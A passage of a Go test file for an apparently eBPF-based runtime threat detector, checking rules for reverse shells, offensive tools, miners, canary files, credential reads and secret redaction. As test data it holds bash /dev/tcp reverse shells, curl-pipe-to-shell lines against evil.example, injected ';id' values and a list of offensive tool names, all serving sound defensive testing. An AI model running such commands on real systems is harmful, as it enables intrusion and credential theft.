			t.Errorf("expected outbound for comm=%q ip=%q, got %q ok=%v", evt.Comm, evt.DestIP, got.RuleID, ok)
		}
	}
	negatives := []models.RuntimeEvent{
		{Kind: models.RuntimeKindNetConnect, Comm: "postgres", DestIP: "10.0.1.5"},
		{Kind: models.RuntimeKindNetConnect, Comm: "postgres", DestIP: "100.64.1.2"},
		{Kind: models.RuntimeKindNetConnect, Comm: "curl", DestIP: "185.220.101.47"},
		{Kind: models.RuntimeKindExec, Comm: "postgres", DestIP: "185.220.101.47"},
		{Kind: models.RuntimeKindNetConnect, Comm: "postgres", DestIP: ""},
	}
	for _, evt := range negatives {
		if got, ok := EvaluateEvent(&evt); ok {
			t.Errorf("unexpected outbound for kind=%q comm=%q ip=%q: %s", evt.Kind, evt.Comm, evt.DestIP, got.RuleID)
		}
	}
}

func TestEvaluateSeverityAndMetadata(t *testing.T) {
	evt := models.RuntimeEvent{Comm: "bash", Args: "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1", Severity: models.SeverityInfo}
	got, ok := EvaluateEvent(&evt)
	if !ok {
		t.Fatal("expected match")
	}
	if evt.Severity != models.SeverityCritical {
		t.Errorf("severity not upgraded: %q", evt.Severity)
	}
	if evt.RuleID != RuleReverseShell || evt.RuleTitle != got.Title || evt.MITRETechnique != got.MITRETechnique {
		t.Errorf("event metadata not populated: %+v", evt)
	}

	evt = models.RuntimeEvent{Comm: "xmrig", Severity: models.SeverityCritical}
	if _, ok := EvaluateEvent(&evt); !ok {
		t.Fatal("expected crypto match")
	}
	if evt.Severity != models.SeverityCritical {
		t.Errorf("severity must not downgrade, got %q", evt.Severity)
	}

	evt = models.RuntimeEvent{Comm: "xmrig"}
	if _, ok := EvaluateEvent(&evt); !ok {
		t.Fatal("expected crypto match")
	}
	if evt.Severity != models.SeverityHigh {
		t.Errorf("severity not applied, got %q", evt.Severity)
	}

	evt = models.RuntimeEvent{}
	if _, ok := EvaluateEvent(&evt); ok {
		t.Fatal("unexpected match")
	}
	if evt.Severity != models.SeverityInfo {
		t.Errorf("unmatched empty severity = %q, want info", evt.Severity)
	}

	evt = models.RuntimeEvent{Severity: models.SeverityLow}
	if _, ok := EvaluateEvent(&evt); ok {
		t.Fatal("unexpected match")
	}
	if evt.Severity != models.SeverityLow {
		t.Errorf("unmatched severity overwritten: %q", evt.Severity)
	}

	if _, ok := EvaluateEvent(nil); ok {
		t.Fatal("nil event must not match")
	}
}

func TestEventToLogEventRoundTrip(t *testing.T) {
	ts := time.Date(2026, 12, 7, 12, 30, 0, 0, time.UTC)
	original := models.RuntimeEvent{
		ID:             "evt-1",
		WorkspaceID:    "ws_default",
		HostID:         "host-1",
		Hostname:       "web-1",
		Timestamp:      ts,
		Kind:           models.RuntimeKindExec,
		Severity:       models.SeverityCritical,
		RuleID:         RuleReverseShell,
		RuleTitle:      "Interactive reverse shell detected",
		MITRETechnique: "T1059.004",
		PID:            4242,
		PPID:           1,
		UID:            0,
		Comm:           "bash",
		Exe:            "/bin/bash",
		Args:           "bash -i >& /dev/tcp/185.220.101.47/4444 0>&1",
		ContainerID:    "abcdef123456",
		DestIP:         "185.220.101.47",
		DestPort:       4444,
		FilePath:       "/var/run/docker.sock",
		SensorMode:     models.RuntimeModeCoreEBPF,
	}

	logEvt := EventToLogEvent(original)
	if logEvt.Source != "ebpf" {
		t.Errorf("Source = %q", logEvt.Source)
	}
	if logEvt.Category != original.Kind {
		t.Errorf("Category = %q", logEvt.Category)
	}
	if logEvt.Severity != original.Severity {
		t.Errorf("Severity = %q", logEvt.Severity)
	}
	if logEvt.Process != original.Comm {
		t.Errorf("Process = %q", logEvt.Process)
	}
	if logEvt.SrcIP != original.DestIP {
		t.Errorf("SrcIP = %q", logEvt.SrcIP)
	}
	if logEvt.Actor != "root" {
		t.Errorf("Actor = %q", logEvt.Actor)
	}
	if !strings.Contains(logEvt.Message, original.RuleTitle) || !strings.Contains(logEvt.Message, original.Comm) {
		t.Errorf("Message missing rule or comm: %q", logEvt.Message)
	}
	for _, key := range []string{"rule_id", "rule_title", "mitre_technique", "pid", "ppid", "uid", "comm", "exe", "args", "container_id", "dest_ip", "dest_port", "file_path", "sensor_mode"} {
		if logEvt.Fields[key] == "" {
			t.Errorf("Fields missing %q: %+v", key, logEvt.Fields)
		}
	}

	roundTripped := LogEventToRuntimeEvent(logEvt)
	if roundTripped.ID != original.ID || roundTripped.WorkspaceID != original.WorkspaceID ||
		roundTripped.HostID != original.HostID || roundTripped.Hostname != original.Hostname {
		t.Errorf("identity fields not preserved: %+v", roundTripped)
	}
	if !roundTripped.Timestamp.Equal(original.Timestamp) {
		t.Errorf("Timestamp = %v", roundTripped.Timestamp)
	}
	if roundTripped.Kind != original.Kind || roundTripped.Severity != original.Severity ||
		roundTripped.RuleID != original.RuleID || roundTripped.RuleTitle != original.RuleTitle ||
		roundTripped.MITRETechnique != original.MITRETechnique {
		t.Errorf("classification not preserved: %+v", roundTripped)
	}
	if roundTripped.PID != original.PID || roundTripped.PPID != original.PPID || roundTripped.UID != original.UID ||
		roundTripped.DestPort != original.DestPort {
		t.Errorf("numeric fields not preserved: %+v", roundTripped)
	}
	if roundTripped.Comm != original.Comm || roundTripped.Exe != original.Exe || roundTripped.Args != original.Args ||
		roundTripped.ContainerID != original.ContainerID || roundTripped.DestIP != original.DestIP ||
		roundTripped.FilePath != original.FilePath || roundTripped.SensorMode != original.SensorMode {
		t.Errorf("string fields not preserved: %+v", roundTripped)
	}
}

func TestEventToLogEventFallbacks(t *testing.T) {
	logEvt := EventToLogEvent(models.RuntimeEvent{Comm: "cat", UID: 1000, Severity: models.SeverityMedium})
	if logEvt.Severity != models.SeverityMedium {
		t.Errorf("Severity = %q", logEvt.Severity)
	}
	if logEvt.Actor != "uid:1000" {
		t.Errorf("Actor = %q", logEvt.Actor)
	}

	evt := LogEventToRuntimeEvent(models.SecurityLogEvent{
		Category:  models.RuntimeKindNetConnect,
		Severity:  models.SeverityHigh,
		Process:   "postgres",
		SrcIP:     "185.220.101.47",
		Timestamp: time.Now().UTC(),
	})
	if evt.Kind != models.RuntimeKindNetConnect || evt.Comm != "postgres" || evt.DestIP != "185.220.101.47" {
		t.Errorf("fallback reconstruction failed: %+v", evt)
	}
	if evt.Severity != models.SeverityHigh {
		t.Errorf("Severity = %q", evt.Severity)
	}

	empty := EventToLogEvent(models.RuntimeEvent{})
	if empty.Severity != models.SeverityInfo {
		t.Errorf("empty event severity = %q", empty.Severity)
	}
	if empty.Message == "" {
		t.Error("empty event message must not be blank")
	}
}

func TestEvaluateOffensiveTooling(t *testing.T) {
	positives := []models.RuntimeEvent{
		{Kind: models.RuntimeKindExec, Comm: "artex"},
		{Kind: models.RuntimeKindExec, Comm: "linpeas.sh"},
		{Kind: models.RuntimeKindExec, Comm: "nmap", Args: "-sV 10.0.0.5"},
		{Kind: models.RuntimeKindExec, Comm: "chisel", Args: "client 1.2.3.4:8080"},
		{Kind: models.RuntimeKindExec, Comm: "msfconsole", Args: "-q"},
		{Kind: models.RuntimeKindExec, Comm: "bash", Exe: "/tmp/artex", Args: "/tmp/artex"},
		{Kind: models.RuntimeKindExec, Comm: "bash", Args: "/tmp/linpeas.sh"},
		{Kind: models.RuntimeKindExec, Comm: "root", Args: "./pspy64 -pf"},
		{Kind: models.RuntimeKindExec, Comm: "ligolo-ng", Args: "proxy"},
		{Kind: models.RuntimeKindExec, Comm: "python3", Args: "sqlmap.py -u http://x"},
		{Kind: models.RuntimeKindExec, Comm: "python3", Args: "/opt/tools/sqlmap.py"},
		{Kind: models.RuntimeKindNetConnect, Comm: "nmap", DestIP: "8.8.8.8"},
		{Kind: "", Comm: "masscan"},
	}
	for _, evt := range positives {
		got, ok := EvaluateEvent(&evt)
		if !ok || got.RuleID != RuleOffensiveTooling {
			t.Errorf("expected offensive tooling for comm=%q exe=%q args=%q, got %q ok=%v", evt.Comm, evt.Exe, evt.Args, got.RuleID, ok)
		}
		if got.Severity != models.SeverityCritical || got.MITRETechnique != "T1588.002" {
			t.Errorf("wrong metadata for %q: %+v", evt.Comm, got)
		}
	}

	negatives := []models.RuntimeEvent{
		{Kind: models.RuntimeKindExec, Comm: "ls", Args: "-la"},
		{Kind: models.RuntimeKindExec, Comm: "nginx"},
		{Kind: models.RuntimeKindExec, Comm: "xpspy"},
		{Kind: models.RuntimeKindExec, Comm: "nmapfoo"},
		{Kind: models.RuntimeKindFileOpen, Comm: "cat", Args: "nmap"},
		{Kind: models.RuntimeKindPrivEsc, Comm: "nmap"},
	}
	for _, evt := range negatives {
		if got, ok := EvaluateEvent(&evt); ok && got.RuleID == RuleOffensiveTooling {
			t.Errorf("unexpected offensive tooling for comm=%q exe=%q args=%q", evt.Comm, evt.Exe, evt.Args)
		}
	}
}

func TestEvaluateOffensiveToolingIgnoresArguments(t *testing.T) {
	negatives := []models.RuntimeEvent{
		{Kind: models.RuntimeKindExec, Comm: "systemctl", Args: "systemctl status nmap"},
		{Kind: models.RuntimeKindExec, Comm: "journalctl", Args: "journalctl -u nmap"},
		{Kind: models.RuntimeKindExec, Comm: "man", Args: "man sliver"},
		{Kind: models.RuntimeKindExec, Comm: "vim", Args: "vim /var/log/nmap.log"},
		{Kind: models.RuntimeKindExec, Comm: "cat", Args: "cat hydra.yml"},
	}
	for _, evt := range negatives {
		if got, ok := EvaluateEvent(&evt); ok {
			t.Errorf("unexpected offensive tooling for comm=%q args=%q: %s", evt.Comm, evt.Args, got.RuleID)
		}
	}
}

func TestEvaluateOffensiveToolingLauncherArguments(t *testing.T) {
	positives := []models.RuntimeEvent{
		{Kind: models.RuntimeKindExec, Comm: "bash", Args: "bash /tmp/linpeas.sh"},
		{Kind: models.RuntimeKindExec, Comm: "python3", Args: "python3 sqlmap.py"},
		{Kind: models.RuntimeKindExec, Comm: "sh", Args: `sh -c "nmap -sV 10.0.0.1"`},
		{Kind: models.RuntimeKindExec, Comm: "sudo", Args: "sudo nmap -sS 10.0.0.1"},
		{Kind: models.RuntimeKindExec, Comm: "bash", Args: "bash -c /tmp/artex"},
	}
	for _, evt := range positives {
		got, ok := EvaluateEvent(&evt)
		if !ok || got.RuleID != RuleOffensiveTooling {
			t.Errorf("expected offensive tooling for comm=%q args=%q, got %q ok=%v", evt.Comm, evt.Args, got.RuleID, ok)
		}
	}
}

func TestValidateCanaryPaths(t *testing.T) {
	got, err := ValidateCanaryPaths([]string{" /etc/secret ", "/root/../root/trap/", "/etc/secret", ""})
	if err != nil {
		t.Fatalf("ValidateCanaryPaths valid error: %v", err)
	}
	want := []string{"/etc/secret", "/root/trap"}
	if len(got) != len(want) {
		t.Fatalf("ValidateCanaryPaths = %#v, want %#v", got, want)
	}
	for i := range want {
		if got[i] != want[i] {
			t.Fatalf("ValidateCanaryPaths[%d] = %q, want %q", i, got[i], want[i])
		}
	}

	for name, input := range map[string][]string{
		"nil":   nil,
		"empty": {},
		"blank": {""},
	} {
		got, err := ValidateCanaryPaths(input)
		if err != nil {
			t.Fatalf("%s: unexpected error: %v", name, err)
		}
		if got == nil || len(got) != 0 {
			t.Fatalf("%s: ValidateCanaryPaths = %#v, want non-nil empty slice", name, got)
		}
	}

	for _, bad := range []string{
		"etc/secret",
		"relative/path",
		"~/trap",
		"/",
		"/etc/a\nb",
		"/etc/a\rb",
		"/etc/a\x00b",
		`/etc/a\b`,
	} {
		if _, err := ValidateCanaryPaths([]string{bad}); err == nil {
			t.Errorf("ValidateCanaryPaths(%q) succeeded, want error", bad)
		}
	}

	for _, msys := range []string{"C:/Program Files/Git/etc/secret", `C:\Program Files\Git\etc\secret`} {
		_, err := ValidateCanaryPaths([]string{msys})
		if err == nil {
			t.Fatalf("ValidateCanaryPaths(%q) succeeded, want error", msys)
		}
		if !strings.Contains(err.Error(), "MSYS_NO_PATHCONV=1") {
			t.Errorf("ValidateCanaryPaths(%q) error = %q, want MSYS_NO_PATHCONV=1 hint", msys, err)
		}
	}
}

func TestNormalizeCanaryPathsRejectsRelativePaths(t *testing.T) {
	got := NormalizeCanaryPaths([]string{"..", "foo/bar", "etc/passwd", "/var/traps/../traps"})
	want := []string{"/var/traps"}
	if len(got) != len(want) || got[0] != want[0] {
		t.Fatalf("NormalizeCanaryPaths = %#v, want %#v", got, want)
	}
}

func TestNormalizeCanaryPaths(t *testing.T) {
	got := NormalizeCanaryPaths([]string{
		" /etc/vulnfrog/canary/ ",
		"",
		"/",
		"   ",
		"/etc/vulnfrog/canary",
		"/etc/vulnfrog/../vulnfrog/canary",
	})
	want := []string{"/etc/vulnfrog/canary"}
	if len(got) != len(want) || got[0] != want[0] {
		t.Fatalf("NormalizeCanaryPaths = %#v, want %#v", got, want)
	}
	if got := NormalizeCanaryPaths(nil); len(got) != 0 {
		t.Fatalf("NormalizeCanaryPaths(nil) = %#v", got)
	}
}

func TestMatchesCanaryPath(t *testing.T) {
	canaries := NormalizeCanaryPaths([]string{"/etc/vulnfrog/canary", "/opt/traps"})
	cases := []struct {
		file string
		want string
		ok   bool
	}{
		{"/etc/vulnfrog/canary", "/etc/vulnfrog/canary", true},
		{"/etc/vulnfrog/canary/", "/etc/vulnfrog/canary", true},
		{"/etc/vulnfrog/canary/loot.txt", "/etc/vulnfrog/canary", true},
		{"/opt/traps/deep/nested", "/opt/traps", true},
		{"/etc/vulnfrog/canary2", "", false},
		{"/etc/vulnfrog/canary/../canary2", "", false},
		{"/etc/vulnfrog/canary/../canary", "/etc/vulnfrog/canary", true},
		{"/etc/vulnfrog", "", false},
		{"/", "", false},
		{"", "", false},
	}
	for _, tc := range cases {
		got, ok := MatchesCanaryPath(tc.file, canaries)
		if ok != tc.ok || got != tc.want {
			t.Errorf("MatchesCanaryPath(%q) = (%q, %v), want (%q, %v)", tc.file, got, ok, tc.want, tc.ok)
		}
	}
	if _, ok := MatchesCanaryPath("/", []string{"/"}); ok {
		t.Error("root canary path must never match")
	}
}

func TestEvaluateCanaryAccess(t *testing.T) {
	canaries := []string{"/etc/vulnfrog/canary"}

	if _, _, ok := EvaluateCanaryAccess(nil, canaries); ok {
		t.Fatal("nil event matched")
	}
	if _, _, ok := EvaluateCanaryAccess(&models.RuntimeEvent{Kind: models.RuntimeKindExec, FilePath: "/etc/vulnfrog/canary"}, canaries); ok {
		t.Fatal("non file_open event matched")
	}
	if _, _, ok := EvaluateCanaryAccess(&models.RuntimeEvent{Kind: models.RuntimeKindFileOpen, FilePath: "/etc/vulnfrog/canary"}, nil); ok {
		t.Fatal("empty canary list matched")
	}

	exact := models.RuntimeEvent{Kind: models.RuntimeKindFileOpen, Comm: "cat", FilePath: "/etc/vulnfrog/canary"}
	match, path, ok := EvaluateCanaryAccess(&exact, canaries)
	if !ok || match.RuleID != RuleCanaryAccess || path != "/etc/vulnfrog/canary" {
		t.Fatalf("exact match failed: match=%+v path=%q ok=%v", match, path, ok)
	}
	if exact.RuleID != RuleCanaryAccess || exact.Severity != models.SeverityCritical || exact.MITRETechnique != "T1083" {
		t.Errorf("event not populated on match: %+v", exact)
	}

	prefix := models.RuntimeEvent{Kind: models.RuntimeKindFileOpen, Comm: "find", FilePath: "/etc/vulnfrog/canary/sub/loot"}
	if _, path, ok := EvaluateCanaryAccess(&prefix, canaries); !ok || path != "/etc/vulnfrog/canary" {
		t.Errorf("directory prefix match failed: path=%q ok=%v", path, ok)
	}

	for _, agent := range []models.RuntimeEvent{
		{Kind: models.RuntimeKindFileOpen, Comm: "vulnfrog-agent", FilePath: "/etc/vulnfrog/canary"},
		{Kind: models.RuntimeKindFileOpen, Comm: "collector", Exe: "/usr/local/bin/vulnfrog-agent", FilePath: "/etc/vulnfrog/canary"},
	} {
		if _, _, ok := EvaluateCanaryAccess(&agent, canaries); ok {
			t.Errorf("vulnfrog-agent must be excluded: %+v", agent)
		}
	}

	sibling := models.RuntimeEvent{Kind: models.RuntimeKindFileOpen, Comm: "cat", FilePath: "/etc/vulnfrog/canary2"}
	if _, _, ok := EvaluateCanaryAccess(&sibling, canaries); ok {
		t.Error("sibling prefix must not match")
	}
}

func TestEvaluateAndRedactEventScrubsSecretsAfterDetection(t *testing.T) {
	cases := []struct {
		name     string
		evt      models.RuntimeEvent
		wantRule string
		secrets  []string
	}{
		{
			name: "reverse shell with env secret",
			evt: models.RuntimeEvent{
				Kind: models.RuntimeKindExec,
				Comm: "bash",
				Args: `bash -c "MYSQL_PWD=supersecret bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"`,
			},
			wantRule: RuleReverseShell,
			secrets:  []string{"supersecret"},
		},
		{
			name: "curl pipe with bearer token",
			evt: models.RuntimeEvent{
				Kind: models.RuntimeKindExec,
				Comm: "curl",
				Args: `curl -H "Authorization: Bearer vf_topsecret123" https://evil.example/p.sh | sh`,
			},
			secrets: []string{"vf_topsecret123"},
		},
		{
			name: "curl pipe with url credentials",
			evt: models.RuntimeEvent{
				Kind: models.RuntimeKindExec,
				Comm: "curl",
				Args: `curl https://admin:s3cr3tPass@evil.example/shell.sh | bash`,
			},
			secrets: []string{"s3cr3tPass"},
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			evt := tc.evt
			if !IsBehavioralCandidate(&evt) {
				t.Fatalf("raw event is not a behavioral candidate: %+v", evt)
			}
			match, ok := EvaluateAndRedactEvent(&evt, nil)
			if tc.wantRule != "" {
				if !ok || match.RuleID != tc.wantRule {
					t.Fatalf("detection = %q ok=%v, want %q", match.RuleID, ok, tc.wantRule)
				}
			}
			if !strings.Contains(evt.Args, "[REDACTED]") {
				t.Errorf("event args not redacted: %q", evt.Args)
			}
			logEvt := EventToLogEvent(evt)
			for _, secret := range tc.secrets {
				if strings.Contains(evt.Args, secret) {
					t.Errorf("event args retained %q: %q", secret, evt.Args)
				}
				if strings.Contains(logEvt.Message, secret) || strings.Contains(logEvt.Fields["args"], secret) {
					t.Errorf("log event retained %q: message=%q args=%q", secret, logEvt.Message, logEvt.Fields["args"])
				}
			}
		})
	}
}

func TestEventToLogEventScrubsSecretsDefensively(t *testing.T) {
	evt := models.RuntimeEvent{
		Kind:     models.RuntimeKindExec,
		Comm:     "curl",
		Severity: models.SeverityInfo,
		Args:     `curl -u admin:hunter2 https://api.example/x?token=abc123`,
	}
	logEvt := EventToLogEvent(evt)
	for _, secret := range []string{"hunter2", "abc123"} {
		if strings.Contains(logEvt.Message, secret) || strings.Contains(logEvt.Fields["args"], secret) {
			t.Errorf("log event retained %q: message=%q args=%q", secret, logEvt.Message, logEvt.Fields["args"])
		}
	}
	if evt.Args != `curl -u admin:hunter2 https://api.example/x?token=abc123` {
		t.Errorf("EventToLogEvent mutated its input: %q", evt.Args)
	}
}

func TestScopedAllowlistFallsThroughToLowerPriorityRules(t *testing.T) {
	allowlist := []string{"runtime-memfd-exec:/dev/shm/hstgr."}
	crypto := models.RuntimeEvent{
		Kind: models.RuntimeKindExec,
		Comm: "hstgr",
		Exe:  "/dev/shm/hstgr.x/f",
		Args: "/dev/shm/hstgr.x/f -o stratum+tcp://pool.example:3333",
	}
	if match, ok := EvaluateEventWithAllowlist(&crypto, allowlist); !ok || match.RuleID != RuleCryptoMiner {
		t.Fatalf("scoped memfd suppression hid crypto miner: %q ok=%v", match.RuleID, ok)
	}
	cred := models.RuntimeEvent{
		Kind:     models.RuntimeKindExec,
		Comm:     "hstgr",
		Exe:      "/dev/shm/hstgr.x/f",
		FilePath: "/etc/shadow",
	}
	if match, ok := EvaluateEventWithAllowlist(&cred, allowlist); !ok || match.RuleID != RuleCredentialAccess {
		t.Fatalf("scoped memfd suppression hid credential access: %q ok=%v", match.RuleID, ok)
	}
}

func TestAllowlistPathArgsHardening(t *testing.T) {
	scoped := []string{"runtime-memfd-exec:/dev/shm/hstgr. --top 15 --top-memory 3 --interval 250ms --host --hash-min-cpu 20"}
	baseArgs := " --top 15 --top-memory 3 --interval 250ms --host --hash-min-cpu 20"
	valid := models.RuntimeEvent{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/hstgr.x/f", Args: "f" + baseArgs}
	if !MatchesAllowlistForRule(&valid, RuleMemfdExec, scoped) {
		t.Fatal("valid scoped path+args did not match")
	}
	cases := []struct {
		name string
		evt  models.RuntimeEvent
	}{
		{"contradictory exe", models.RuntimeEvent{Kind: models.RuntimeKindExec, Comm: "bash", Exe: "/usr/bin/bash", Args: "/dev/shm/hstgr.x/f" + baseArgs}},
		{"case mismatch", models.RuntimeEvent{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/hstgr.x/f", Args: "f --TOP 15 --top-memory 3 --interval 250ms --host --hash-min-cpu 20"}},
		{"truncated args", models.RuntimeEvent{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/hstgr.x/f", Args: "f" + baseArgs + " " + strings.Repeat("a", 2048)}},
		{"unsafe metachar extra", models.RuntimeEvent{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/hstgr.x/f", Args: "f" + baseArgs + " extra;id"}},
		{"unsafe path extra", models.RuntimeEvent{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/hstgr.x/f", Args: "f" + baseArgs + " /etc/shadow"}},
		{"unsafe url extra", models.RuntimeEvent{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/hstgr.x/f", Args: "f" + baseArgs + " http://evil"}},
		{"unsafe dotdot extra", models.RuntimeEvent{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/hstgr.x/f", Args: "f" + baseArgs + " ../x"}},
		{"extra unknown option", models.RuntimeEvent{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/hstgr.x/f", Args: "f" + baseArgs + " --evil"}},
		{"missing option value", models.RuntimeEvent{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/hstgr.x/f", Args: "f --top 15 --top-memory 3 --interval 250ms --host --hash-min-cpu"}},
		{"missing trailing option", models.RuntimeEvent{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/hstgr.x/f", Args: "f --top 15 --top-memory 3 --interval 250ms --host"}},
	}
	for _, tc := range cases {
		if MatchesAllowlistForRule(&tc.evt, RuleMemfdExec, scoped) {
			t.Errorf("%s unexpectedly matched allowlist", tc.name)
		}
		if match, ok := EvaluateEventWithAllowlist(&tc.evt, scoped); !ok || match.RuleID != RuleMemfdExec {
			t.Errorf("%s was not detected as memfd exec: %q ok=%v", tc.name, match.RuleID, ok)
		}
	}
	legacy := []string{"/opt/My App/"}
	legacyEvt := models.RuntimeEvent{Kind: models.RuntimeKindExec, Comm: "monitor", Exe: "/opt/My App/monitor"}
	if !MatchesAllowlist(&legacyEvt, legacy) {
		t.Error("legacy path with spaces must remain a path-prefix allowlist entry")
	}
	spacedArgs := []string{"/opt/My App/bin --flag"}
	spacedEvt := models.RuntimeEvent{Kind: models.RuntimeKindExec, Comm: "bin", Exe: "/opt/My App/bin", Args: "bin --flag"}
	if !MatchesAllowlist(&spacedEvt, spacedArgs) {
		t.Error("path with spaces plus flag did not match")
	}
}

func TestAllowlistIPv6Matching(t *testing.T) {
	const addr = "2606:4700:4700::1111"
	exact := models.RuntimeEvent{Kind: models.RuntimeKindNetConnect, Comm: "postgres", DestIP: addr, DestPort: 8125}
	if !MatchesAllowlist(&exact, []string{addr}) {
		t.Error("unscoped IPv6 exact address did not match")
	}
	if match, ok := EvaluateEventWithAllowlist(&exact, []string{addr}); ok {
		t.Errorf("unscoped IPv6 allowlist did not suppress match: %q", match.RuleID)
	}
	scoped := []string{"runtime-suspicious-outbound:[" + addr + "]:443"}
	byPort := models.RuntimeEvent{Kind: models.RuntimeKindNetConnect, Comm: "postgres", DestIP: addr, DestPort: 443}
	if MatchesAllowlist(&byPort, scoped) {
		t.Error("scoped IPv6 entry matched unscoped check")
	}
	if !MatchesAllowlistForRule(&byPort, RuleSuspiciousOutbound, scoped) {
		t.Error("scoped IPv6 addr:port did not match")
	}
	if match, ok := EvaluateEventWithAllowlist(&byPort, scoped); ok {
		t.Errorf("scoped IPv6 addr:port allowlist did not suppress: %q", match.RuleID)
	}
	wrongPort := models.RuntimeEvent{Kind: models.RuntimeKindNetConnect, Comm: "postgres", DestIP: addr, DestPort: 444}
	if MatchesAllowlistForRule(&wrongPort, RuleSuspiciousOutbound, scoped) {
		t.Error("scoped IPv6 matched wrong port")
	}
	if match, ok := EvaluateEventWithAllowlist(&wrongPort, scoped); !ok || match.RuleID != RuleSuspiciousOutbound {
		t.Errorf("wrong-port IPv6 event not detected: %q ok=%v", match.RuleID, ok)
	}
	if !MatchesAllowlist(&byPort, []string{"[" + addr + "]:443"}) {
		t.Error("unscoped IPv6 addr:port did not match")
	}
}

func TestRootMaintenanceShadowReadHardening(t *testing.T) {
	blocked := []models.RuntimeEvent{
		{Kind: models.RuntimeKindFileOpen, UID: 0, Comm: "evil", Args: "/usr/bin/perl /usr/share/debconf/frontend /usr/sbin/needrestart -m u", FilePath: "/etc/shadow"},
		{Kind: models.RuntimeKindFileOpen, UID: 0, Comm: "python3.evil", Exe: "/usr/bin/python3.evil", Args: "/usr/bin/python3.evil /usr/share/debconf/frontend /usr/lib/needrestart/apt-pinvoke -m u", FilePath: "/etc/shadow"},
		{Kind: models.RuntimeKindFileOpen, UID: 0, Comm: "perl", Exe: "/usr/bin/../../tmp/perl", Args: "/usr/bin/perl /usr/share/debconf/frontend /usr/sbin/needrestart -m u", FilePath: "/etc/shadow"},
		{Kind: models.RuntimeKindFileOpen, UID: 0, Comm: "perl", Exe: "/usr/bin/perl", Args: "/usr/bin/perl /usr/share/debconf/frontend /usr/sbin/needrestart -c /tmp/evil.conf", FilePath: "/etc/shadow"},
		{Kind: models.RuntimeKindFileOpen, UID: 0, Comm: "perl", Exe: "/usr/bin/perl", Args: "/usr/bin/perl /usr/share/debconf/frontend /usr/sbin/needrestart --config /tmp/evil.conf", FilePath: "/etc/gshadow"},
	}
	for i, evt := range blocked {
		got, ok := EvaluateEvent(&evt)
		if !ok || got.RuleID != RuleCredentialAccess {
			t.Errorf("blocked[%d] not flagged as credential access, got %q ok=%v", i, got.RuleID, ok)
		}
	}
}

func TestRootMaintenanceShellHardening(t *testing.T) {
	blocked := []models.RuntimeEvent{
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -c -- /usr/lib/update-notifier/update-motd-updates-available\ncurl http://evil"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -c -- /usr/lib/update-notifier/update-motd-updates-available;id"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -c -- /usr/lib/update-notifier/update-motd-updates-available|id"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -c -- test -x /usr/lib/needrestart/a && /usr/lib/needrestart/b"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -c -- /usr/lib/update-notifier/update-motd-updates-available && curl http://evil"},
	}
	for i, evt := range blocked {
		if isTrustedRootMaintenanceExec(&evt) {
			t.Errorf("blocked[%d] was wrongly trusted", i)
		}
	}
	allowed := models.RuntimeEvent{
		Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash",
		Args: "sh -c -- test -x /usr/lib/needrestart/apt-pinvoke && /usr/lib/needrestart/apt-pinvoke -m u 2>/dev/null || true",
	}
	if !isTrustedRootMaintenanceExec(&allowed) {
		t.Error("valid maintenance shell command was rejected")
	}
}

func TestEnrichFromProcMarksTruncatedCmdline(t *testing.T) {
	for _, tail := range []string{"\x00", " "} {
		procRoot := t.TempDir()
		dir := filepath.Join(procRoot, "88")
		if err := os.MkdirAll(dir, 0o755); err != nil {
			t.Fatal(err)
		}
		raw := strings.Repeat("a", maxProcCmdlineBytes-1) + tail + "extra"
		if err := os.WriteFile(filepath.Join(dir, "cmdline"), []byte(raw), 0o644); err != nil {
			t.Fatal(err)
		}
		evt := models.RuntimeEvent{PID: 88}
		EnrichFromProc(procRoot, &evt)
		if !strings.HasSuffix(evt.Args, truncatedCmdlineMarker) {
			t.Errorf("tail %q: Args = %q, want truncation marker suffix", tail, evt.Args)
		}
		if !isTruncatedOrControlArgs(evt.Args) {
			t.Errorf("tail %q: truncated args not rejected", tail)
		}
	}
}

func TestRootMaintenanceExemptionsRejectTruncationAndControlChars(t *testing.T) {
	for _, rawArgs := range []string{
		"/usr/bin/perl /usr/share/debconf/frontend /usr/sbin/needrestart -m u" + truncatedCmdlineMarker,
		"/usr/bin/perl\x0b/usr/share/debconf/frontend /usr/sbin/needrestart -m u",
		"/usr/bin/perl\f/usr/share/debconf/frontend /usr/sbin/needrestart -m u",
	} {
		evt := models.RuntimeEvent{
			Kind: models.RuntimeKindFileOpen, UID: 0, Comm: "frontend", Exe: "/usr/bin/perl",
			Args: rawArgs, FilePath: "/etc/shadow",
		}
		if got, ok := EvaluateEvent(&evt); !ok || got.RuleID != RuleCredentialAccess {
			t.Errorf("args %q not flagged: %q ok=%v", rawArgs, got.RuleID, ok)
		}
		execEvt := models.RuntimeEvent{Kind: models.RuntimeKindExec, UID: 0, Comm: "perl", Exe: "/usr/bin/perl", Args: rawArgs}
		if isTrustedRootMaintenanceExec(&execEvt) {
			t.Errorf("exec args %q wrongly trusted", rawArgs)
		}
	}
}

func TestRootMaintenanceInterpreterCorroborationAndStrictGrammar(t *testing.T) {
	blocked := []models.RuntimeEvent{
		{Kind: models.RuntimeKindFileOpen, UID: 0, Comm: "python3", Exe: "/usr/bin/python3", Args: "/usr/bin/python3 /usr/share/debconf/frontend /usr/sbin/needrestart -m u", FilePath: "/etc/shadow"},
